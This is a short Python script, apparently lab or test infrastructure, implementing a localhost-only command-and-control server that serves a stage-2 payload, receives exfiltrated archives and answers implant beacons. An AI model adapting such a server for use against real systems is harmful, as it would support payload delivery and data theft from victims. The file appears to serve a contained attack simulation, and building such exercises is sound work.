"""Minimal local "command and control" server for attack/run_attack.sh.

    python3 c2.py PORT DIR

GET  /update.sh  -> the stage-2 payload (DIR/update.sh)
POST /upload     -> stores the exfiltrated archive in DIR/received/
GET  /beacon     -> "sleep" (the implant checks in and is told to wait)
Listens on 127.0.0.1 only. Nothing here touches the rest of the system.
"""
import os
import sys
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

PORT, DIR = int(sys.argv[1]), sys.argv[2]


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def _send(self, body, ctype="text/plain"):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if self.path.startswith("/update.sh"):
            with open(os.path.join(DIR, "update.sh"), "rb") as f:
                self._send(f.read(), "application/x-sh")
        else:
            self._send(b"sleep")

    def do_POST(self):
        data = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        os.makedirs(os.path.join(DIR, "received"), exist_ok=True)
        with open(os.path.join(DIR, "received", f"upload-{time.time_ns()}.bin"), "wb") as f:
            f.write(data)
        self._send(b"ok")


HTTPServer(("127.0.0.1", PORT), Handler).serve_forever()
